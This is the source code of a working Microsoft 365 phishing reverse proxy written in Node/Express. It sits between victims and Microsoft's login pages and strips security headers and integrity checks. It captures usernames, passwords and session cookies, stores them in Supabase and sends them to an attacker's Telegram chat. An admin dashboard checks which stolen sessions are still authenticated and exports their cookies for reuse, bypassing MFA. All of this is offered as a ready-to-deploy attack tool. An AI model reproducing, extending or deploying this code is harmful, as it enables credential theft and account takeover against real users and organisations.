/* ============================================================
   M365 session-capturing reverse proxy — Node/Render edition
   Env: SUPABASE_URL · SUPABASE_KEY · ADMIN_KEY
        TG_TOKEN · TG_CHAT (optional)
   ============================================================ */

import express from "express";
import crypto from "node:crypto";
import { BOOTSTRAP, PREFILL } from "./inject.js";

const LOGIN_HOST = "login.microsoftonline.com";
const MSA_HOST = "login.live.com";

const ALLOWED = new Set([
  LOGIN_HOST,
  MSA_HOST,
  "aadcdn.msauth.net",
  "aadcdn.msftauth.net",
  "logincdn.msauth.net",
  "aadcdn.msauthimages.net"
]);

const INJECT_HOSTS = new Set([LOGIN_HOST, MSA_HOST]);

const STRIP = new Set([
  "content-security-policy",
  "content-security-policy-report-only",
  "x-frame-options",
  "content-encoding",
  "content-length",
  "strict-transport-security",
  "clear-site-data",
  "cross-origin-opener-policy",
  "cross-origin-embedder-policy",
  "cross-origin-resource-policy",
  "report-to",
  "nel",
  "alt-svc"
]);

const ENV = process.env;
const app = express();

app.set("trust proxy", 1);
app.disable("etag");
app.disable("x-powered-by");

/* ---------------- helpers ---------------- */

function originOf(req) {
  const xf = (req.headers["x-forwarded-proto"] || "").split(",")[0].trim();
  const proto = xf || req.protocol || "https";
  return `${proto}://${req.get("host")}`;
}

function clientIp(req) {
  const xf = (req.headers["x-forwarded-for"] || "").split(",")[0].trim();
  return xf || req.ip || "";
}

function sidCookie(sid) {
  return `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=None; Max-Age=86400`;
}

/* ---------------- supabase ---------------- */

async function sb(path, init = {}) {
  if (!ENV.SUPABASE_URL || !ENV.SUPABASE_KEY) return null;
  try {
    const r = await fetch(`${ENV.SUPABASE_URL}/rest/v1/${path}`, {
      ...init,
      headers: {
        apikey: ENV.SUPABASE_KEY,
        Authorization: `Bearer ${ENV.SUPABASE_KEY}`,
        "Content-Type": "application/json",
        Prefer: "return=minimal",
        ...(init.headers || {})
      }
    });
    if (!r.ok) console.log("sb", r.status, await r.text());
    return r;
  } catch (e) {
    console.log("sb", String(e));
    return null;
  }
}

async function sbUpsert(row) {
  await sb("sessions?on_conflict=sid", {
    method: "POST",
    headers: { Prefer: "resolution=merge-duplicates,return=minimal" },
    body: JSON.stringify(row)
  });
}

async function sbPatch(sid, row) {
  await sb(`sessions?sid=eq.${encodeURIComponent(sid)}`, {
    method: "PATCH",
    body: JSON.stringify(row)
  });
}

async function sbJar(sid) {
  const r = await sb(`sessions?sid=eq.${encodeURIComponent(sid)}&select=jar`, {
    method: "GET"
  });
  if (!r || !r.ok) return {};
  try {
    const [row] = await r.json();
    return row?.jar || {};
  } catch { return {}; }
}

/* ---------------- jar cache (cuts DB round-trips) ---------------- */

const cache = new Map();
const CACHE_MS = 5000;

function cacheGet(sid) {
  const e = cache.get(sid);
  if (!e || e.exp < Date.now()) return null;
  return e.jar;
}

function cacheSet(sid, jar) {
  cache.set(sid, { jar, exp: Date.now() + CACHE_MS });
  if (cache.size > 500) cache.delete(cache.keys().next().value);
}

async function jarGet(sid) {
  const hit = cacheGet(sid);
  if (hit) return hit;
  const jar = await sbJar(sid);
  cacheSet(sid, jar);
  return jar;
}

function cookieHeader(jar, path) {
  return Object.entries(jar)
    .filter(([, c]) => path.startsWith(c.path || "/"))
    .map(([n, c]) => `${n}=${c.value}`)
    .join("; ");
}

async function jarAdd(sid, list) {
  if (!list.length) return;
  const jar = await jarGet(sid);

  for (const raw of list) {
    const [pair, ...attrs] = raw.split(";");
    const i = pair.indexOf("=");
    if (i < 0) continue;

    const name = pair.slice(0, i).trim();
    const value = pair.slice(i + 1).trim();
    const pathAttr = attrs.find((a) => /^\s*path=/i.test(a));
    const dead = value === "" || attrs.some((a) => /expires=thu, 01 jan 1970/i.test(a));

    if (dead) delete jar[name];
    else jar[name] = { value, path: pathAttr ? pathAttr.split("=")[1].trim() : "/" };
  }

  cacheSet(sid, jar);
  await sbPatch(sid, { jar, updated: new Date().toISOString() });
}

/* ---------------- telegram ---------------- */

const TG_LIMIT = 3800;
const tgSent = new Map();

async function tgCall(method, form) {
  if (!ENV.TG_TOKEN || !ENV.TG_CHAT) return;
  try {
    const r = await fetch(`https://api.telegram.org/bot${ENV.TG_TOKEN}/${method}`, {
      method: "POST", body: form
    });
    if (!r.ok) console.log("tg", r.status, await r.text());
  } catch (e) { console.log("tg", String(e)); }
}

async function tgText(text) {
  for (let i = 0; i < text.length; i += TG_LIMIT) {
    const fd = new FormData();
    fd.append("chat_id", ENV.TG_CHAT);
    fd.append("disable_web_page_preview", "true");
    fd.append("text", text.slice(i, i + TG_LIMIT));
    await tgCall("sendMessage", fd);
  }
}

async function tgJar(sid) {
  const jar = await jarGet(sid);
  const lines = ["# Netscape HTTP Cookie File", ""];
  for (const [n, c] of Object.entries(jar))
    lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
      "TRUE", "0", n, c.value].join("\t"));

  const fd = new FormData();
  fd.append("chat_id", ENV.TG_CHAT);
  fd.append("caption", `${sid}\n${Object.keys(jar).length} cookies`);
  fd.append("document",
    new Blob([lines.join("\n")], { type: "text/plain" }),
    `cookies-${sid.slice(0, 10)}.txt`);
  await tgCall("sendDocument", fd);
}

/* ---------------- logging ---------------- */

async function record(sid, payload) {
  const now = new Date().toISOString();
  const ua = payload.ua || "";

  await sb("events", {
    method: "POST",
    body: JSON.stringify({ sid, payload, at: now })
  });

  if (payload.type === "creds") {
    await sbUpsert({
      sid,
      login: payload.login || "",
      passwd: payload.passwd || "",
      ua,
      ip: payload.ip || "",
      updated: now
    });

    await tgText([
      "M365 CREDS",
      `login: ${payload.login || "-"}`,
      `password: ${payload.passwd || "-"}`,
      `sid: ${sid}`,
      `ip: ${payload.ip || "-"}`,
      `ua: ${ua}`
    ].join("\n"));
    await tgJar(sid);
    tgSent.set(sid, Date.now());
    return;
  }

  if (payload.type === "cookies") {
    const jar = await jarGet(sid);
    await sbPatch(sid, { jar, ua, updated: now });

    const last = tgSent.get(sid) || 0;
    if (Date.now() - last > 8000) {
      tgSent.set(sid, Date.now());
      await tgJar(sid);
    }
  }
}

/* ---------------- rewriting ---------------- */

function rewriteUrls(text, origin) {
  const esc = origin.replace(/\//g, "\\/");
  const hosts = [...ALLOWED].join("|");

  text = text.replace(new RegExp(`https:\\\\/\\\\/(${hosts})`, "g"),
    (_, h) => `${esc}\\\\/__h\\\\/${h}`);

  return text.replace(new RegExp(`https://(${hosts})`, "g"),
    (_, h) => `${origin}/__h/${h}`);
}

function rewriteHtml(html, origin, inject) {
  let out = rewriteUrls(html, origin)
    .replace(/\s+integrity="[^"]*"/gi, "")
    .replace(/<base[^>]*>/gi, "");

  if (inject) {
    if (/<\/body>/i.test(out)) out = out.replace(/<\/body>/i, PREFILL + "</body>");
    else out += PREFILL;
  }
  return out;
}

/* ---------------- probe ---------------- */

async function probe(sid) {
  const jar = await jarGet(sid);
  const r0 = await sb(`sessions?sid=eq.${encodeURIComponent(sid)}&select=ua`, { method: "GET" });
  let ua = "Mozilla/5.0";
  try { const [row] = await r0.json(); if (row?.ua) ua = row.ua; } catch {}

  const url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize" +
    "?client_id=4765445b-32c6-49b0-83e6-1d93765276ca" +
    "&redirect_uri=https%3A%2F%2Fwww.office.com&response_type=code&scope=openid";

  try {
    const r = await fetch(url, {
      headers: { cookie: cookieHeader(jar, "/"), "user-agent": ua },
      redirect: "manual"
    });
    const loc = r.headers.get("location") || "";
    return { live: /[?&]code=/.test(loc), status: r.status, location: loc.slice(0, 300) };
  } catch (e) {
    return { live: false, status: 0, location: String(e).slice(0, 200) };
  }
}

/* ---------------- admin ---------------- */

app.get("/__ping", (_req, res) => res.type("text").send("ok"));

function guard(req, res, next) {
  if (ENV.ADMIN_KEY && req.query.key !== ENV.ADMIN_KEY)
    return res.status(403).send("forbidden");
  next();
}

app.get("/__diag", guard, async (req, res) => {
  const out = {
    node: process.version,
    proto: req.protocol,
    xfp: req.headers["x-forwarded-proto"] || null,
    origin: originOf(req),
    hasAdminKey: !!ENV.ADMIN_KEY,
    hasSupabase: !!(ENV.SUPABASE_URL && ENV.SUPABASE_KEY),
    hasTelegram: !!(ENV.TG_TOKEN && ENV.TG_CHAT),
    gotSidCookie: !!req.headers.cookie
  };

  try {
    const r = await fetch(`https://${LOGIN_HOST}/`, {
      redirect: "manual",
      headers: { "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" }
    });
    const ct = r.headers.get("content-type") || "";
    const body = ct.toLowerCase().includes("text/html") ? await r.text() : "";
    out.upstream = {
      status: r.status,
      contentType: ct,
      bytes: body.length,
      rewritten: body.includes("/__h/"),
      injected: body.includes("__pfAuto")
    };
  } catch (e) {
    out.upstream = { error: String(e) };
  }

  res.json(out);
});

const PAGE = (body) => `<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>sessions</title><style>
:root{color-scheme:dark}
body{margin:0;padding:20px;background:#0e1116;color:#d7dde5;
font:13px/1.5 ui-monospace,SFMono-Regular,Consolas,monospace}
h1{font-size:15px;margin:0 0 4px;font-weight:600;letter-spacing:.04em;
text-transform:uppercase;color:#8fb6ff}
p.sub{margin:0 0 18px;color:#6b7684;font-size:12px}
table{width:100%;border-collapse:collapse}
th,td{text-align:left;padding:7px 10px;border-bottom:1px solid #1d232c;vertical-align:top}
th{color:#6b7684;font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.06em}
tr:hover td{background:#141922}
code{color:#9fe8b0;word-break:break-all}
.pill{display:inline-block;padding:1px 7px;border-radius:9px;font-size:11px;font-weight:600}
.live{background:#123a22;color:#5be08a}
.dead{background:#3a1a1a;color:#ff8f8f}
a{color:#8fb6ff;text-decoration:none}a:hover{text-decoration:underline}
.acts a{margin-right:9px}
</style></head><body>${body}</body></html>`;

app.get("/__dash", guard, async (req, res) => {
  const r = await sb("sessions?select=sid,login,passwd,ua,updated,jar&order=updated.desc&limit=40",
    { method: "GET" });
  let list = [];
  try { list = await r.json(); } catch {}

  const q = `key=${encodeURIComponent(req.query.key || "")}`;
  const rows = [];

  for (const s of list) {
    const p = await probe(s.sid);
    rows.push(`<tr>
<td><code>${s.sid}</code></td>
<td>${s.login ? `<code>${s.login}</code>` : "—"}</td>
<td>${s.passwd ? `<code>${s.passwd}</code>` : "—"}</td>
<td>${s.jar ? Object.keys(s.jar).length : 0}</td>
<td>${s.ua ? s.ua.slice(0, 44) : "—"}</td>
<td>${new Date(s.updated).toISOString().replace("T", " ").slice(0, 19)}</td>
<td><span class="pill ${p.live ? "live" : "dead"}">${p.live ? "LIVE" : "dead"}</span></td>
<td class="acts">
  <a href="/__replay/${s.sid}?${q}">probe</a>
  <a href="/__json/${s.sid}?${q}">json</a>
  <a href="/__jar/${s.sid}?${q}">curl</a>
  <a href="/__events/${s.sid}?${q}">log</a>
  <a href="/__del/${s.sid}?${q}">del</a>
</td></tr>`);
  }

  const ref = ENV.SUPABASE_URL ? new URL(ENV.SUPABASE_URL).hostname.split(".")[0] : "";
  const sbLink = ref
    ? ` · <a href="https://supabase.com/dashboard/project/${ref}/editor" target="_blank" rel="noopener">supabase</a>`
    : "";

  res.type("html").send(PAGE(`<h1>captured sessions</h1>
<p class="sub">${rows.length} shown · ${new Date().toISOString().slice(0, 19)}Z${sbLink}</p>
<table><thead><tr>
<th>sid</th><th>login</th><th>password</th><th>cookies</th><th>ua</th><th>last</th><th>state</th><th></th>
</tr></thead><tbody>
${rows.join("") || `<tr><td colspan="8">nothing captured yet</td></tr>`}
</tbody></table>`));
});

const sidGuard = (req, res, next) => {
  if (!/^[a-f0-9]{16,}$/i.test(req.params.sid))
    return res.status(400).send("bad sid");
  next();
};

app.get("/__events/:sid", guard, sidGuard, async (req, res) => {
  const r = await sb(
    `events?sid=eq.${encodeURIComponent(req.params.sid)}&select=payload,at&order=at.asc`,
    { method: "GET" });
  try { res.json(await r.json()); } catch { res.json([]); }
});

app.get("/__replay/:sid", guard, sidGuard, async (req, res) => {
  const p = await probe(req.params.sid);
  const jar = await jarGet(req.params.sid);
  res.json({
    sid: req.params.sid, ...p,
    cookies: Object.keys(jar).length,
    note: p.live ? "authenticated — usable" : "not authenticated (MFA pending or expired)"
  });
});

app.get("/__jar/:sid", guard, sidGuard, async (req, res) => {
  const jar = await jarGet(req.params.sid);
  const lines = ["# Netscape HTTP Cookie File", ""];
  for (const [n, c] of Object.entries(jar))
    lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
      "TRUE", "0", n, c.value].join("\t"));
  res.setHeader("Content-Type", "text/plain;charset=utf-8");
  res.setHeader("Content-Disposition", "attachment; filename=cookies.txt");
  res.send(lines.join("\n"));
});

app.get("/__json/:sid", guard, sidGuard, async (req, res) => {
  const jar = await jarGet(req.params.sid);
  res.json(Object.entries(jar).map(([n, c]) => ({
    domain: ".login.microsoftonline.com", name: n, value: c.value,
    path: c.path || "/", secure: true, httpOnly: true, sameSite: "no_restriction"
  })));
});

app.get("/__del/:sid", guard, sidGuard, async (req, res) => {
  await sb(`sessions?sid=eq.${encodeURIComponent(req.params.sid)}`, { method: "DELETE" });
  cache.delete(req.params.sid);
  tgSent.delete(req.params.sid);
  res.redirect(`/__dash?key=${encodeURIComponent(req.query.key || "")}`);
});

/* ---------------- bootstrap ---------------- */

app.get(["/", "/__start"], (_req, res) => {
  res.setHeader("Cache-Control", "no-store");
  res.type("html").send(BOOTSTRAP);
});

/* ---------------- proxy ---------------- */

app.all("*", express.raw({ type: () => true, limit: "5mb" }), async (req, res) => {
  const origin = originOf(req);
  const search = req.originalUrl.includes("?")
    ? req.originalUrl.slice(req.originalUrl.indexOf("?")) : "";

  let host = LOGIN_HOST;
  let p = req.path + search;

  const m = req.path.match(/^\/__h\/([^/]+)(\/.*)?$/);
  if (m) {
    host = decodeURIComponent(m[1]);
    p = (m[2] || "/") + search;
    if (!ALLOWED.has(host)) return res.status(400).send("bad host");
  }

  const cookieIn = req.headers.cookie || "";
  let sid = (cookieIn.match(/(?:^|;\s*)__sid=([a-f0-9]{16,})/i) || [])[1];
  const minted = !sid;
  if (!sid) sid = crypto.randomBytes(16).toString("hex");

  if (minted) await sbUpsert({ sid, updated: new Date().toISOString() });

  const jar = await jarGet(sid);

  const headers = {};
  for (const [k, v] of Object.entries(req.headers)) {
    if (/^(host|cf-|x-forwarded|x-real-ip|cookie|referer|origin|accept-encoding|content-length|connection)$/i.test(k)) continue;
    headers[k] = v;
  }
  headers["host"] = host;
  headers["referer"] = `https://${host}${p}`;
  if (!["GET", "HEAD"].includes(req.method)) headers["origin"] = `https://${host}`;
  headers["accept-encoding"] = "identity";

  const up = cookieHeader(jar, p);
  if (up) headers["cookie"] = up;

  let body;
  if (!["GET", "HEAD"].includes(req.method) && req.body?.length) body = req.body;

  if (body) {
    const ct = req.headers["content-type"] || "";
    if (/x-www-form-urlencoded|json/i.test(ct)) {
      const f = new URLSearchParams(body.toString());
      const login = f.get("login") || f.get("username");
      const passwd = f.get("passwd") || f.get("password");
      if (login || passwd) {
        await record(sid, {
          type: "creds", login, passwd, url: p,
          ua: req.headers["user-agent"] || "", ip: clientIp(req)
        });
      }
    }
  }

  let upstream;
  try {
    upstream = await fetch(`https://${host}${p}`, {
      method: req.method, headers, body, redirect: "manual"
    });
  } catch (e) {
    return res.status(502).send(String(e));
  }

  const setCookies = upstream.headers.getSetCookie?.() || [];
  if (setCookies.length) {
    await jarAdd(sid, setCookies);
    await record(sid, { type: "cookies", url: p });
  }

  for (const [k, v] of upstream.headers) {
    if (STRIP.has(k.toLowerCase()) || k.toLowerCase() === "set-cookie") continue;
    res.setHeader(k, v);
  }

  for (const raw of setCookies)
    res.append("set-cookie",
      raw.replace(/;\s*domain=[^;]*/gi, "").replace(/;\s*secure/gi, "; Secure"));

  if (minted) res.append("set-cookie", sidCookie(sid));

  res.setHeader("Vary", "Cookie");

  const loc = upstream.headers.get("location");
  if (loc) {
    const t = new URL(loc, `https://${host}${p}`);
    res.setHeader("location", ALLOWED.has(t.hostname)
      ? `${origin}/__h/${t.hostname}${t.pathname}${t.search}`
      : t.toString());
  }

  const ct = (upstream.headers.get("content-type") || "").toLowerCase();

  if (ct.includes("text/html")) {
    const html = await upstream.text();
    const inject = INJECT_HOSTS.has(host);
    return res.status(upstream.status).send(rewriteHtml(html, origin, inject));
  }
  if (ct.includes("javascript") || ct.includes("css")) {
    return res.status(upstream.status)
      .send(rewriteUrls(await upstream.text(), origin));
  }

  res.status(upstream.status).send(Buffer.from(await upstream.arrayBuffer()));
});

const PORT = ENV.PORT || 3000;
app.listen(PORT, () => {
  console.log("up on", PORT);
  if (!ENV.SUPABASE_URL || !ENV.SUPABASE_KEY)
    console.log("warn: SUPABASE_URL / SUPABASE_KEY missing — cookie jar will not persist");
  if (!ENV.ADMIN_KEY)
    console.log("warn: ADMIN_KEY unset — /__dash is public");
});
